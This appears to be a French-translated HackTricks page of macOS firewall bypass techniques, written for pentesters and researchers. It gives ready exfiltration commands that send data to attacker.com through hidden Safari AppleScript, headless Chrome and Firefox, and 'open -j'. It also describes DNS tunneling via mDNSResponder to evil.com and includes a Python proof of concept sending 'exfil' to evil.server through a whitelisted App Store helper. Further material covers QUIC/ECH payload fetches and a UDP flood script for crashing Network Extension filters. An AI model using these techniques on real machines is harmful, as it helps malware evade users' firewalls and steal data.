# <span class="translation-source-anchor" id="contournement-des-pare-feu-sur-macos"></span><span class="translation-source-anchor" id="macos-bypassing-firewalls"></span>Contournement des pare-feu sous macOS

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="techniques-identifiées"></span><span class="translation-source-anchor" id="found-techniques"></span>Techniques découvertes

Les techniques suivantes se sont avérées efficaces avec certaines applications de pare-feu sous macOS.

### <span class="translation-source-anchor" id="abus-des-noms-de-whitelist"></span><span class="translation-source-anchor" id="abusing-whitelist-names"></span>Exploiter les noms de la liste blanche

- Par exemple, appeler le logiciel malveillant avec des noms de processus macOS bien connus comme **`launchd`**

### <span class="translation-source-anchor" id="synthetic-click"></span>Clic synthétique

- Si le pare-feu demande l’autorisation à l’utilisateur, faire **cliquer sur Autoriser** au logiciel malveillant

### <span class="translation-source-anchor" id="use-apple-signed-binaries"></span>**Utiliser des binaires signés par Apple**

- Comme **`curl`**, mais aussi d’autres comme **`whois`**

### <span class="translation-source-anchor" id="domaines-apple-connus"></span><span class="translation-source-anchor" id="well-known-apple-domains"></span>Domaines Apple bien connus

Le pare-feu pourrait autoriser les connexions vers des domaines Apple bien connus tels que **`apple.com`** ou **`icloud.com`**. iCloud pourrait servir de C2.

### <span class="translation-source-anchor" id="generic-bypass"></span>Contournement générique

Quelques idées à essayer pour contourner les pare-feu

### <span class="translation-source-anchor" id="check-allowed-traffic"></span>Vérifier le trafic autorisé

Connaître le trafic autorisé vous aidera à identifier les domaines potentiellement inscrits sur liste blanche ou les applications autorisées à y accéder

```bash
lsof -i TCP -sTCP:ESTABLISHED
```

### <span class="translation-source-anchor" id="abusing-dns"></span>Abus du DNS

Sur macOS, un processus ne communique **pas** directement avec le serveur DNS. La résolution des noms est assurée par **XPC** par **`mDNSResponder`** (`/usr/sbin/mDNSResponder`), un daemon système signé par Apple. Ainsi, chaque requête quitte la machine sous forme de trafic **provenant de `mDNSResponder`**, plutôt que du processus qui en est à l’origine. Les pare-feu ont donc tendance à faire entièrement confiance à ce daemon — le bloquer interromprait la résolution des noms pour tout le système.<sup>[[1]](#references)</sup>

Le DNS devient ainsi un canal qui reste ouvert même lorsque le pare-feu bloque les propres sockets du malware :<sup>[[1]](#references)</sup>

1. Le malware tente de se connecter à `evil.com`. Le pare-feu examine sa **propre** connexion sortante et la **bloque**.
2. Le malware demande plutôt à `mDNSResponder` de **résoudre** `evil.com`, via XPC.
3. Le pare-feu examine la requête qui en résulte, voit que son origine est le résolveur de confiance signé par Apple et l'**autorise**.
4. La requête atteint le serveur DNS — et si l’attaquant exploite le serveur faisant autorité pour `evil.com`, il contrôle les deux extrémités de l’échange.

Puisque l’attaquant possède cette zone, aucune « connexion » n’est jamais nécessaire : les données sont exfiltrées dans les **étiquettes interrogées** (par exemple, `<encoded-chunk>.evil.com`) et les commandes sont renvoyées dans les **enregistrements de réponse** (TXT, A, CNAME…), ce qui correspond à du tunneling DNS classique transitant par un processus entièrement autorisé.

Tout processus sans privilèges peut piloter directement le daemon ; c’est un moyen simple de confirmer que cette voie est ouverte :

```bash
# resolution is performed by mDNSResponder on the caller's behalf
dns-sd -G v4v6 evil.com
```

### <span class="translation-source-anchor" id="via-les-apps-browser"></span><span class="translation-source-anchor" id="via-browser-apps"></span>Via les applications de navigateur

- **oascript**

```applescript
tell application "Safari"
    run
    tell application "Finder" to set visible of process "Safari" to false
    make new document
    set the URL of document 1 to "https://attacker.com?data=data%20to%20exfil
end tell
```

- Google Chrome

```bash
"Google Chrome" --crash-dumps-dir=/tmp --headless "https://attacker.com?data=data%20to%20exfil"
```

- Firefox

```bash
firefox-bin --headless "https://attacker.com?data=data%20to%20exfil"
```

- Safari

```bash
open -j -a Safari "https://attacker.com?data=data%20to%20exfil"
```

### <span class="translation-source-anchor" id="via-process-injections"></span><span class="translation-source-anchor" id="via-processes-injections"></span>Via des injections dans les processus

Si vous pouvez **injecter du code dans un processus** autorisé à se connecter à n’importe quel serveur, vous pourriez contourner les protections du pare-feu :


{{#ref}}
macos-proces-abuse/
{{#endref}}

---

## <span class="translation-source-anchor" id="vulnérabilités-récentes-permettant-de-bypass-le-firewall-de-macos-2023-2025"></span><span class="translation-source-anchor" id="recent-macos-firewall-bypass-vulnerabilities-2023-2025"></span>Vulnérabilités récentes permettant de contourner le pare-feu de macOS (2023-2025)

### <span class="translation-source-anchor" id="contournement-du-filtre-de-contenu-web-screen-time--cve-2024-44206"></span><span class="translation-source-anchor" id="web-content-filter-screen-time-bypass--cve-2024-44206"></span>Contournement du filtre de contenu web (Temps d’écran) – **CVE-2024-44206**
En juillet 2024, Apple a corrigé un bogue critique dans Safari/WebKit qui neutralisait le « filtre de contenu web » à l’échelle du système, utilisé par les contrôles parentaux de Temps d’écran.
Un URI spécialement conçu (par exemple, avec « :// » encodé deux fois dans l’URL) n’est pas reconnu par l’ACL de Temps d’écran, mais est accepté par WebKit ; la requête est donc envoyée sans filtrage. Tout processus capable d’ouvrir une URL (y compris du code en bac à sable ou non signé) peut ainsi accéder à des domaines explicitement bloqués par l’utilisateur ou par un profil MDM.<sup>[[2]](#references)</sup>

Test pratique (système non corrigé) :

```bash
open "http://attacker%2Ecom%2F./"   # should be blocked by Screen Time
# if the patch is missing Safari will happily load the page
```

### <span class="translation-source-anchor" id="bug-dordre-des-règles-de-packet-filter-pf-dans-les-premières-versions-de-macos-14--sonoma-"></span><span class="translation-source-anchor" id="packet-filter-pf-rule-ordering-bug-in-early-macos-14-sonoma"></span>Bug d’ordonnancement des règles de Packet Filter (PF) dans les premières versions de macOS 14 « Sonoma »
Pendant le cycle bêta de macOS 14, Apple a introduit une régression dans le wrapper en espace utilisateur autour de **`pfctl`**.
Les règles ajoutées avec le mot-clé `quick` (utilisé par de nombreux kill switches de VPN) étaient silencieusement ignorées, provoquant des fuites de trafic même lorsqu’une interface graphique de VPN/pare-feu indiquait *bloqué*. Le bug a été confirmé par plusieurs fournisseurs de VPN et corrigé dans la RC 2 (build 23A344).<sup>[[6]](#references)</sup>

Vérification rapide des fuites :

```bash
pfctl -sr | grep quick       # rules are present…
sudo tcpdump -n -i en0 not port 53   # …but packets still leave the interface
```

### <span class="translation-source-anchor" id="abus-des-services-helper-signés-par-apple-legacy--pre-macos-112"></span><span class="translation-source-anchor" id="abusing-apple-signed-helper-services-legacy--pre-macos-112"></span>Abus des services auxiliaires signés par Apple (ancien – antérieur à macOS 11.2)
Avant macOS 11.2, la **`ContentFilterExclusionList`** permettait à environ 50 binaires Apple, tels que **`nsurlsessiond`** et l’App Store, de contourner tous les pare-feu à filtres de sockets implémentés avec le framework Network Extension (LuLu, Little Snitch, etc.).
Un malware pouvait simplement lancer un processus exclu — ou y injecter du code — et faire transiter son propre trafic par le socket déjà autorisé. Apple a complètement supprimé la liste d’exclusion dans macOS 11.2, mais cette technique reste pertinente sur les systèmes qui ne peuvent pas être mis à niveau.<sup>[[3]](#references)</sup>

Exemple de preuve de concept (antérieur à 11.2) :

```python
import subprocess, socket
# Launch excluded App Store helper (path collapsed for clarity)
subprocess.Popen(['/System/Applications/App\\ Store.app/Contents/MacOS/App Store'])
# Connect through the inherited socket
s = socket.create_connection(("evil.server", 443))
s.send(b"exfil...")
```

### <span class="translation-source-anchor" id="quicech-to-evade-network-extension-domain-filters-macos-12"></span>QUIC/ECH pour contourner les filtres de domaine de Network Extension (macOS 12+)
Les fournisseurs NEFilter Packet/Data se basent sur le SNI/ALPN du TLS ClientHello. Avec **HTTP/3 sur QUIC (UDP/443)** et le **Encrypted Client Hello (ECH)**, le SNI reste chiffré, NetExt ne peut pas analyser le flux et les règles de nom d’hôte échouent souvent en mode fail-open, permettant aux logiciels malveillants d’atteindre des domaines bloqués sans toucher au DNS.<sup>[[5]](#references)</sup>

PoC minimal :

```bash
# Chrome/Edge – force HTTP/3 and ECH
/Applications/Google\ Chrome.app/Contents/MacOS/Google\ Chrome \
  --enable-quic --origin-to-force-quic-on=attacker.com:443 \
  --enable-features=EncryptedClientHello --user-data-dir=/tmp/h3test \
  https://attacker.com/payload

# cURL 8.10+ built with quiche
curl --http3-only https://attacker.com/payload
```

Si QUIC/ECH est toujours activé, il s’agit d’une voie facile pour contourner le filtrage des noms d’hôte.

### <span class="translation-source-anchor" id="instabilité-de-network-extension-dans-macos-15--sequoia--20242025"></span><span class="translation-source-anchor" id="macos-15-sequoia-network-extension-instability-20242025"></span>Instabilité de Network Extension sous macOS 15 « Sequoia » (2024–2025)
Les premières versions 15.0/15.1 font planter les filtres tiers **Network Extension** (LuLu, Little Snitch, Defender, SentinelOne, etc.). Lorsque le filtre redémarre, macOS supprime ses règles de flux et de nombreux produits échouent en mode ouvert. Inonder le filtre de milliers de flux UDP de courte durée (ou forcer QUIC/ECH) peut déclencher le plantage à répétition et ouvrir une fenêtre pour le C2/l’exfiltration, tandis que l’interface graphique indique toujours que le pare-feu est en cours d’exécution.<sup>[[4]](#references)</sup>

Reproduction rapide (machine de labo sécurisée) :

```bash
# create many short UDP flows to exhaust NE filter queues
python3 - <<'PY'
import socket, os
for i in range(5000):
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    s.sendto(b'X'*32, ('1.1.1.1', 53))
PY
# watch for NetExt crash / reconnect loop
log stream --predicate 'subsystem == "com.apple.networkextension"' --style syslog
```

---

## <span class="translation-source-anchor" id="conseils-doutillage-pour-les-versions-modernes-de-macos"></span><span class="translation-source-anchor" id="tooling-tips-for-modern-macos"></span>Conseils sur les outils pour macOS moderne

1. Inspectez les règles PF actuelles générées par les pare-feu graphiques :
   ```bash
   sudo pfctl -a com.apple/250.ApplicationFirewall -sr
   ```
2. Répertoriez les binaires qui possèdent déjà le droit *réseau sortant* (utile pour s’appuyer dessus) :
   ```bash
   codesign -d --entitlements :- /path/to/bin 2>/dev/null \
       | plutil -extract com.apple.security.network.client xml1 -o - -
   ```
3. Enregistrez par programmation votre propre filtre de contenu Network Extension en Objective-C/Swift.  
   Un PoC minimal sans root qui transmet les paquets à un socket local est disponible dans le code source de **LuLu** de Patrick Wardle.

## <span class="translation-source-anchor" id="references"></span>Références

- [1] [DEF CON 26 - Patrick Wardle - Fire & Ice : créer et contourner les pare-feu macOS](https://www.youtube.com/watch?v=UlT5KFTMn2k)
- [2] [Le contournement du filtre de contenu web d’Apple permet un accès sans restriction au contenu bloqué (CVE-2024-44206) - Nosebeard Labs](https://nosebeard.co/advisories/nbl-001.html)
- [3] [Apple supprime une fonctionnalité de macOS qui permettait aux apps de contourner la sécurité du pare-feu - The Hacker News](https://thehackernews.com/2021/01/apple-removes-macos-feature-that.html)
- [4] [Des produits de cybersécurité tombent en panne après la mise à jour macOS Sequoia - SecurityWeek](https://www.securityweek.com/cybersecurity-products-conking-out-after-macos-sequoia-update/)
- [5] [Utiliser la protection réseau pour empêcher les connexions de macOS à des sites malveillants - Microsoft Defender for Endpoint | Microsoft Learn](https://learn.microsoft.com/en-us/defender-endpoint/network-protection-macos)
- [6] [Le bug du pare-feu de macOS 14 Sonoma est corrigé ! - Blog de Mullvad VPN](https://mullvad.net/en/blog/2023/9/22/macos-14-sonoma-firewall-bug-fixed)

{{#include ../../banners/hacktricks-training.md}}
